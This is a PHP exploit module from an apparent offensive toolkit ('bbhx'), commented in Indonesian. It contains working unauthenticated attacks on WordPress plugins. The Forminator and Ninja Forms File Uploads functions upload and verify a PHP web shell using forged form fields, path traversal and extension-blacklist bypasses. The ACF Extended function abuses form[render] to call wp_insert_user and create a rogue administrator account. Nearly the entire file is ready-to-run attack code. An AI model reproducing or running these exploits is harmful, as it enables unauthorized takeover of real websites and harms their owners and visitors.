<?php
/**
 * bbhx — mod-forms
 * modul unauth: Forminator (CVE-2026-15748), Ninja Forms File Uploads (CVE-2026-0740), ACF Extended (CVE-2025-13486)
 *
 * Pecahan dari bbhx.php (monolith). Di-require oleh bbhx.php.
 */

// ------------------------------------------------------------------ Forminator (CVE-2026-15748)
/** required? di markup Forminator (data-required="true", class ...-required, atau atribut required) */
function forminator_required($tag) {
    if (bbhx_has_attr($tag, 'required')) return true;
    $dr = bbhx_attr($tag, 'data-required');
    if ($dr !== null) {
        $dr = strtolower(trim((string) $dr));
        if (!in_array($dr, ['', 'false', '0', 'no'], true)) return true;
    }
    $cls = (string) bbhx_attr($tag, 'class', '');
    return (bool) preg_match('/(?:^|\s)[^\s]*required(?:\s|$)/i', $cls);
}

/** parse form custom Forminator dari HTML satu halaman (form_id, field upload, kandidat carrier Select, isian required) */
function forminator_parse_forms($html, $pageUrl) {
    $out = [];
    if (!preg_match_all('/<form\b([^>]*)>(.*?)<\/form>/is', $html, $fm, PREG_SET_ORDER)) return $out;
    foreach ($fm as $f) {
        $a = $f[1]; $inner = $f[2]; $ftag = '<form ' . $a . '>';
        $isForminator = preg_match('/\bforminator-(?:custom-form|module-\d+)\b/i', $a)
            || has($inner, 'forminator_submit_form_custom-forms');
        if (!$isForminator) continue;
        $formId = (string) bbhx_attr($ftag, 'data-form-id', '');
        if ($formId === '' && preg_match('/\bforminator-module-(\d+)\b/i', $a, $m)) $formId = $m[1];
        if ($formId === '' || !ctype_digit($formId)) continue;

        // select + nilai default (opsi selected / opsi pertama)
        $selects = []; $carriers = [];
        if (preg_match_all('/<select\b([^>]*)>(.*?)<\/select>/is', $inner, $sm, PREG_SET_ORDER)) {
            foreach ($sm as $s) {
                $stag = '<select ' . $s[1] . '>';
                $name = (string) bbhx_attr($stag, 'name', '');
                if ($name === '') continue;
                $val = ''; $first = '';
                if (preg_match_all('/<option\b([^>]*)>/i', $s[2], $om, PREG_SET_ORDER)) {
                    foreach ($om as $o) {
                        $otag = '<option ' . $o[1] . '>';
                        $v = (string) bbhx_attr($otag, 'value', '');
                        if ($first === '' && $v !== '') $first = $v;
                        if (bbhx_has_attr($otag, 'selected')) { $val = $v; break; }
                    }
                }
                $selects[$name] = $val !== '' ? $val : $first;
                if (!bbhx_has_attr($stag, 'multiple') && !bbhx_has_attr($stag, 'disabled') && !preg_match('/\[\]$/', $name)) {
                    $carriers[] = $name;
                }
            }
        }

        $hidden = []; $values = []; $uploads = [];
        if (preg_match_all('/<(input|textarea)\b([^>]*)>/i', $inner, $tm, PREG_SET_ORDER)) {
            foreach ($tm as $t) {
                $kind = strtolower($t[1]); $tag = '<' . $kind . ' ' . $t[2] . '>';
                $name = bbhx_attr($tag, 'name');
                if ($name === null || $name === '') continue;
                $type = $kind === 'textarea' ? 'textarea' : strtolower((string) bbhx_attr($tag, 'type', 'text'));
                if ($type === 'file') { $uploads[$name] = true; continue; }
                if (in_array($type, ['submit', 'button', 'image', 'reset'], true)) continue;
                if (bbhx_has_attr($tag, 'disabled')) continue;
                if ($type === 'hidden') { $hidden[$name] = (string) bbhx_attr($tag, 'value', ''); continue; }
                if (preg_match('/^input_\d+$/', $name)) continue; // honeypot Forminator: jangan diisi
                $val = (string) bbhx_attr($tag, 'value', '');
                if ($type === 'radio' || $type === 'checkbox') {
                    $v = $val !== '' ? $val : '1';
                    if (!isset($values[$name]) || bbhx_has_attr($tag, 'checked')) $values[$name] = $v;
                    continue;
                }
                if (!isset($values[$name])) $values[$name] = '';
                if ($val !== '') $values[$name] = $val;
                elseif ($values[$name] === '' && forminator_required($tag)) $values[$name] = bbhx_dummy_value($type, $name);
            }
        }
        foreach ($selects as $n => $v) { if (!isset($values[$n]) || $values[$n] === '') $values[$n] = $v; }

        $action = $hidden['action'] ?? 'forminator_submit_form_custom-forms';
        if ($action !== 'forminator_submit_form_custom-forms') continue;
        // carrier forged record: utamakan select-N
        $carrier = '';
        foreach ($carriers as $cn) { if (preg_match('/^select-\d+$/', $cn)) { $carrier = $cn; break; } }
        if ($carrier === '' && $carriers) $carrier = $carriers[0];

        $out[] = [
            'page' => $pageUrl, 'form_id' => $formId, 'action' => $action,
            'form_type' => $hidden['form_type'] ?? 'default',
            'render_id' => $hidden['render_id'] ?? '0',
            'page_id' => $hidden['page_id'] ?? '',
            'current_url' => $hidden['current_url'] ?? $pageUrl,
            'nonce' => $hidden['forminator_nonce'] ?? '',
            'hidden' => $hidden,
            'values' => $values,
            'uploads' => array_keys($uploads),
            'carrier' => $carrier,
        ];
    }
    return $out;
}

function forminator_get_nonce(Http $h, $formId) {
    $r = $h->request($h->u('/wp-admin/admin-ajax.php'), ['action' => 'forminator_get_nonce', 'form_id' => (string) $formId]);
    $j = json_decode((string) $r['body'], true);
    if (is_array($j) && !empty($j['success']) && isset($j['data']) && is_string($j['data']) && trim($j['data']) !== '') return trim($j['data']);
    return '';
}

function forminator_media_urls(Http $h, $search) {
    $urls = [];
    foreach (['/?rest_route=/wp/v2/media', '/wp-json/wp/v2/media'] as $ep) {
        $qs = ($search !== '' ? 'search=' . rawurlencode($search) . '&' : '') . 'per_page=50&_fields=id,source_url';
        $r = $h->request($h->u($ep) . (has($ep, '?') ? '&' : '?') . $qs);
        if ($r['code'] !== 200) continue;
        $j = json_decode((string) $r['body'], true);
        if (!is_array($j)) continue;
        foreach ($j as $it) {
            if (!empty($it['source_url']) && is_string($it['source_url'])) $urls[] = $it['source_url'];
        }
        if ($urls) break;
    }
    return $urls;
}

/** cari attachment hasil upload forged (nama file = <random12>-<outName>), prioritas yg di /forminator/ */
function forminator_find_uploads(Http $h, $baseName, $outName) {
    $suffix = '-' . $outName;
    $lists = [forminator_media_urls($h, $baseName)];
    if (empty($lists[0])) $lists[] = forminator_media_urls($h, '');
    $pref = []; $other = [];
    foreach ($lists as $urls) {
        foreach ($urls as $u) {
            $path = (string) parse_url($u, PHP_URL_PATH);
            $base = basename($path !== '' ? $path : $u);
            if (strlen($base) <= strlen($suffix) || substr($base, -strlen($suffix)) !== $suffix) continue;
            if (stripos($u, '/forminator/') !== false) $pref[$u] = true;
            else $other[$u] = true;
        }
    }
    return array_merge(array_keys($pref), array_keys($other));
}

/**
 * Modul unauth Forminator custom form (CVE-2026-15748, <= 1.56.1).
 * Forged Select record (field_type=upload + additional-type regex ph(p)) -> upload .php tanpa auth;
 * URL file dicari lewat REST media (attachment karena field_array[use_library]=1).
 */
function try_forminator(Http $h, $shellName, $knownPatched = false) {
    if (!class_exists('CURLStringFile')) { warn('forminator: butuh PHP 8.1+ (CURLStringFile tidak tersedia)'); return null; }
    $baseName = preg_replace('/[^A-Za-z0-9._-]/', '', (string) pathinfo($shellName, PATHINFO_FILENAME));
    if ($baseName === '' || $baseName === '.') $baseName = 'bbhx';
    $outName = $baseName . '.php';
    if ($knownPatched) {
        warn('forminator terdeteksi versi > 1.56.1 -> sudah ditambal utk CVE-2026-15748 (unauth upload via forged Select record)');
        return null;
    }
    $payload = local_shell_file();
    $png = base64_decode('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8DwHwAFAAH/q842iQAAAABJRU5ErkJggg==');
    $pages = bbhx_page_urls($h);
    dbg('forminator: ' . count($pages) . ' halaman kandidat');
    $seen = []; $tried = 0; $reason = ''; $sawForm = false; $sawUpload = false; $sawSelect = false;
    foreach ($pages as $pu) {
        $r = bbhx_fetch_page($h, $pu);
        if ($r['code'] !== 200) continue;
        foreach (forminator_parse_forms($r['body'], $pu) as $c) {
            $fid = $c['form_id'];
            if (isset($seen[$fid])) continue;
            $seen[$fid] = true; $sawForm = true;
            if ($tried >= 8) break 2;
            if (!$c['uploads']) { $reason = 'form ' . $fid . ' gak punya field Upload'; continue; }
            $sawUpload = true;
            if ($c['carrier'] === '') { $reason = 'form ' . $fid . ' gak punya field Select (carrier forged record)'; continue; }
            $sawSelect = true;
            $tried++;
            $nonce = $c['nonce'] !== '' ? $c['nonce'] : forminator_get_nonce($h, $fid);
            if ($nonce === '') { $reason = 'form ' . $fid . ': nonce gak ketemu'; dim($reason); continue; }

            $post = [];
            foreach ($c['hidden'] as $k => $v) { if ($k !== 'forminator_nonce') $post[$k] = $v; }
            $post['action'] = $c['action'];
            $post['form_id'] = $fid;
            $post['form_type'] = $c['form_type'];
            $post['render_id'] = $c['render_id'];
            $post['forminator_nonce'] = $nonce;
            if ($c['page_id'] !== '') $post['page_id'] = $c['page_id'];
            if ($c['current_url'] !== '') $post['current_url'] = $c['current_url'];
            foreach ($c['values'] as $k => $v) {
                if ($k === $c['carrier']) continue;
                if (in_array($k, $c['uploads'], true)) continue;
                $post[$k] = $v;
            }
            $car = $c['carrier'];
            $post[$car . '[return]'] = '1';
            $post[$car . '[name]'] = 'bbhxpwn';
            $post[$car . '[field_type]'] = 'upload';
            $post[$car . '[field_array][element_id]'] = 'bbhxpwn';
            $post[$car . '[field_array][file-type]'] = 'single';
            $post[$car . '[field_array][upload-method]'] = 'single';
            $post[$car . '[field_array][custom-files]'] = '1';
            $post[$car . '[field_array][filetypes][0]'] = 'jpg';
            $post[$car . '[field_array][additional-type]'] = 'ph(p)|text/x-php';
            $post[$car . '[field_array][use_library]'] = '1';
            foreach ($c['uploads'] as $uf) $post[$uf] = new CURLStringFile($png, 'placeholder.png', 'image/png');
            $post['bbhxpwn'] = new CURLFile($payload, 'text/x-php', $outName);

            info('coba form Forminator: form_id=' . $fid . ' carrier=' . $car . ' upload=' . implode(',', $c['uploads']) . ' @ ' . $pu);
            $resp = $h->request($h->u('/wp-admin/admin-ajax.php'), $post);
            $j = json_decode((string) $resp['body'], true);
            if (!is_array($j) || empty($j['success'])) {
                $msg = is_array($j) ? json_encode($j['data'] ?? $j, JSON_UNESCAPED_UNICODE) : substr(trim(strip_tags((string) $resp['body'])), 0, 160);
                $reason = 'form ' . $fid . ': submit ditolak: ' . substr((string) $msg, 0, 180);
                dim($reason);
                continue;
            }
            ok('Forminator submit sukses (form ' . $fid . ') -> cari file di REST media...');
            $cands = forminator_find_uploads($h, $baseName, $outName);
            if (!$cands) {
                $reason = 'form ' . $fid . ': submit sukses tapi file gak ketemu via REST media (REST diblok / form pakai payment / upload tmp)';
                dim($reason);
                continue;
            }
            foreach ($cands as $cu) {
                if (verify_shell($h, $cu)) return $cu;
            }
            $reason = 'form ' . $fid . ': file ketemu di media tapi tidak dieksekusi sbg PHP: ' . $cands[0];
            warn($reason);
            dim('server mungkin blokir eksekusi PHP di wp-content/uploads (mis. .htaccess/nginx)');
            return null;
        }
    }
    if ($reason !== '') warn('forminator: ' . $reason);
    if (!$sawForm) warn('forminator: form custom Forminator gak ketemu di ' . count($pages) . ' halaman');
    elseif (!$sawUpload) dim('form Forminator ketemu tapi gak ada field Upload');
    elseif (!$sawSelect) dim('form Forminator ketemu tapi gak ada field Select (butuh utk forged record)');
    return null;
}

// ------------------------------------------------------------------ Ninja Forms File Uploads (CVE-2026-0740)
/** nonce dari respons nf_fu_get_new_nonce; '' kalau gagal (mis. patched >= 3.3.27 balas success:false) */
function nfu_parse_nonce($body) {
    $j = json_decode((string) preg_replace('/^\xEF\xBB\xBF/', '', (string) $body), true);
    if (!is_array($j) || empty($j['success']) || !isset($j['data']) || !is_array($j['data'])) return '';
    $n = $j['data']['nonce'] ?? '';
    return (is_string($n) && preg_match('/^[A-Za-z0-9_-]{4,}$/', $n)) ? $n : '';
}

/** daftar vektor upload NFU (param image_jpg -> URL hasil) sesuai versi; <= 3.3.26 */
function nfu_vectors($version, $baseName) {
    $tmp = '/wp-content/uploads/ninja-forms/tmp/';
    $v = [];
    if ($version === null || version_compare($version, '3.3.24', '<=')) {
        // <= 3.3.24: param temp-name (image_jpg) dipakai mentah utk move_uploaded_file -> ../../../ = wp-content/
        $v[] = ['dest' => '../../../' . $baseName . '.php', 'url' => '/wp-content/' . $baseName . '.php', 'label' => 'traversal .php -> wp-content/'];
        $v[] = ['dest' => $baseName . '.php', 'url' => $tmp . $baseName . '.php', 'label' => 'tmp .php'];
    }
    if ($version === null || version_compare($version, '3.3.25', '==')) {
        // 3.3.25: traversal di-sanitize, blacklist cuma 7 ekstensi -> .phtml lolos di tmp
        $v[] = ['dest' => $baseName . '.phtml', 'url' => $tmp . $baseName . '.phtml', 'label' => '.phtml di tmp (3.3.25)'];
    }
    if ($version === null || (version_compare($version, '3.3.24', '>') && version_compare($version, '3.3.26', '<='))) {
        // 3.3.25/3.3.26: blacklist belum mencakup .pht (butuh server map .pht ke PHP)
        $v[] = ['dest' => $baseName . '.pht', 'url' => $tmp . $baseName . '.pht', 'label' => '.pht di tmp (3.3.26)'];
    }
    return $v;
}

/**
 * Modul unauth Ninja Forms File Uploads <= 3.3.26 (CVE-2026-0740).
 * Nonce diminta utk field_id random (tanpa form/field asli); upload file bernama image.jpg (lolos cek ekstensi),
 * tapi parameter POST image_jpg bikin file ditulis ke nama tujuan pilihan kita (traversal .php / .pht).
 */
function try_ninjaforms(Http $h, $shellName, $knownPatched = false, $version = null) {
    if ($knownPatched) {
        warn('ninja-forms-uploads v' . $version . ' terdeteksi -> sudah ditambal utk CVE-2026-0740 (butuh <= 3.3.26; >= 3.3.27 pakai whitelist nama tujuan)');
        return null;
    }
    $baseName = preg_replace('/[^A-Za-z0-9]/', '', (string) pathinfo($shellName, PATHINFO_FILENAME));
    if ($baseName === '') $baseName = 'bbhx';
    $payload = local_shell_file();
    $ajax = $h->u('/wp-admin/admin-ajax.php');

    // 1) nonce utk field_id random 16 digit (1-9); di <= 3.3.26 gak ada cek field/form
    $fid = '';
    for ($i = 0; $i < 16; $i++) $fid .= (string) random_int(1, 9);
    $r = $h->request($ajax, http_build_query(['action' => 'nf_fu_get_new_nonce', 'field_id' => $fid]), null, ['Content-Type: application/x-www-form-urlencoded']);
    $nonce = nfu_parse_nonce($r['body']);
    if ($nonce === '') {
        $trim = trim((string) $r['body']);
        if ($trim === '0' || $trim === '') warn('ninja-forms-uploads: endpoint nf_fu_get_new_nonce gak jawab (plugin kemungkinan tidak aktif)');
        else warn('ninja-forms-uploads: gagal dapetin nonce (kemungkinan versi patched >= 3.3.27 atau diblok): ' . substr(preg_replace('/\s+/', ' ', strip_tags($trim)), 0, 140));
        return null;
    }
    dbg('ninja-forms-uploads: nonce=' . $nonce . ' field_id=' . $fid);

    $vectors = nfu_vectors($version, $baseName);
    $blockedMsg = '';
    foreach ($vectors as $vec) {
        info('coba ninja-forms-uploads [' . $vec['label'] . '] -> ' . $vec['dest']);
        $post = [
            'action'   => 'nf_fu_upload',
            'nonce'    => $nonce,
            'form_id'  => $fid,
            'field_id' => $fid,
            'image_jpg' => $vec['dest'],
            'files-' . $fid => new CURLFile($payload, 'image/jpeg', 'image.jpg'),
        ];
        $resp = $h->request($ajax, $post);
        $j = json_decode((string) $resp['body'], true);
        $errs = is_array($j) ? ($j['errors'] ?? []) : [];
        $files = (is_array($j) && isset($j['data']['files']) && is_array($j['data']['files'])) ? $j['data']['files'] : [];
        $tmpName = isset($files[0]['tmp_name']) ? (string) $files[0]['tmp_name'] : '';
        if ($errs) {
            $msg = implode('; ', array_map('strval', (array) $errs));
            if ($blockedMsg === '') $blockedMsg = $msg;
            dim('ditolak: ' . substr($msg, 0, 160));
            continue;
        }
        if ($tmpName === '') {
            dim('respons tanpa file: ' . substr(preg_replace('/\s+/', ' ', strip_tags((string) $resp['body'])), 0, 140));
            continue;
        }
        $url = $h->u($vec['url']);
        if (verify_shell($h, $url)) {
            ok('ninja-forms-uploads: file mendarat di ' . $vec['url'] . ' & eksekusi PHP OK');
            return $url;
        }
        // file mungkin ada tapi tidak dieksekusi sbg PHP (.pht/.phtml gak dipetakan ke PHP handler, atau uploads deny)
        $chk = $h->request($url);
        if ($chk['code'] === 200 && (has($chk['body'], '<?php') || has($chk['body'], '$_GET'))) {
            warn('ninja-forms-uploads: file ke-upload di ' . $vec['url'] . ' (HTTP 200) tapi TIDAK dieksekusi sbg PHP di server ini');
            $ext = pathinfo($vec['url'], PATHINFO_EXTENSION);
            if (in_array($ext, ['pht', 'phtml'], true)) dim('server ini gak map .' . $ext . ' ke PHP handler; andalkan server yg punya AddType .' . $ext . ' atau target versi <= 3.3.24 (traversal .php)');
            return null;
        }
        warn('ninja-forms-uploads: upload dilaporkan sukses (tmp_name=' . $tmpName . ') tapi file gak bisa diakses/dieksekusi di ' . $vec['url'] . ' (HTTP ' . $chk['code'] . ')');
        return null;
    }
    if ($blockedMsg !== '') warn('ninja-forms-uploads: semua vektor ditolak: ' . substr($blockedMsg, 0, 180));
    else warn('ninja-forms-uploads: exploit gagal');
    return null;
}

// ------------------------------------------------------------------ ACF Extended (CVE-2025-13486)
/**
 * Nonce 'acf_nonce' + versi ACF dari inline script `acf.data = {...}` di halaman yg nge-render form ACF/ACF Extended.
 * Format (ACF_Assets::print_footer_scripts): {"admin_url":...,"ajaxurl":...,"nonce":"<10 hex>","acf_version":"X.Y.Z",...}
 */
function acfe_parse_nonce($html) {
    if (preg_match('/"nonce":"([a-f0-9]{8,16})","acf_version":"([^"]+)"/', (string) $html, $m)) {
        return ['nonce' => $m[1], 'acf_version' => $m[2]];
    }
    return null;
}

/** cari halaman yg bocorin acf.data.nonce (halaman dgn form ACF Extended: shortcode [acfe_form] / widget form) */
function acfe_find_nonce(Http $h, $max = 60) {
    foreach (bbhx_page_urls($h, $max) as $u) {
        $r = bbhx_fetch_page($h, $u);
        if ($r['code'] !== 200) continue;
        $n = acfe_parse_nonce($r['body']);
        if ($n) { $n['page'] = $u; return $n; }
    }
    return null;
}

/**
 * Modul unauth ACF Extended 0.9.0.5 - 0.9.1.1 (CVE-2025-13486).
 * Endpoint AJAX nopriv `acfe/form/render_form_ajax`: `form[render]` diterusin ke call_user_func_array() di
 * prepare_form(); isi callable `wp_insert_user` + array $form (user_login/user_email/user_pass/role) sbg argumen
 * -> user administrator baru dibuat tanpa login. Butuh halaman yg nge-render form ACF (nonce acf_nonce di acf.data).
 * Verifikasi: login pakai akun baru (wp_login) -> $creds diisi buat tahap login+pasang shell.
 */
function try_acfextended(Http $h, &$creds = null, $knownPatched = false, $version = null) {
    if ($knownPatched) {
        warn('acf-extended v' . $version . ' terdeteksi -> sudah ditambal utk CVE-2025-13486 (butuh <= 0.9.1.1; >= 0.9.2 callable dari input form[render] diblok)');
        return false;
    }
    $found = acfe_find_nonce($h);
    if (!$found) {
        warn('acf-extended: nonce acf_nonce gak ketemu di halaman mana pun (butuh page yg nge-render form ACF Extended: shortcode [acfe_form] / widget form -> acf.data.nonce)');
        return false;
    }
    dbg('acf-extended: nonce=' . $found['nonce'] . ' (acf ' . $found['acf_version'] . ') dari ' . $found['page']);
    $host = parse_url($h->base, PHP_URL_HOST) ?: 'example.com';
    $user = 'bbhx_' . bin2hex(random_bytes(3));
    $pass = 'Bbhx!' . bin2hex(random_bytes(5)) . 'aA1';
    $email = $user . '@' . preg_replace('/[^A-Za-z0-9.-]/', '', $host);
    info('acf-extended: coba bikin admin via form[render]=wp_insert_user (nonce dari ' . $found['page'] . ')...');
    $r = $h->request($h->u('/wp-admin/admin-ajax.php'), [
        'action'            => 'acfe/form/render_form_ajax',
        'nonce'             => $found['nonce'],
        'form[render]'      => 'wp_insert_user',
        'form[user_login]'  => $user,
        'form[user_email]'  => $email,
        'form[user_pass]'   => $pass,
        'form[role]'        => 'administrator',
    ]);
    dbg('acf-extended: HTTP ' . $r['code'] . ' len=' . strlen((string) $r['body']));
    if (!wp_login($h, $user, $pass)) {
        $trim = preg_replace('/\s+/', ' ', strip_tags((string) $r['body']));
        warn('acf-extended: akun admin gagal dibuat/di-login (HTTP ' . $r['code'] . '; respons: ' . substr($trim, 0, 140) . ')');
        return false;
    }
    ok('acf-extended: akun administrator baru dibuat -> ' . $user);
    $creds = ['user' => $user, 'pass' => $pass, 'email' => $email];
    return true;
}


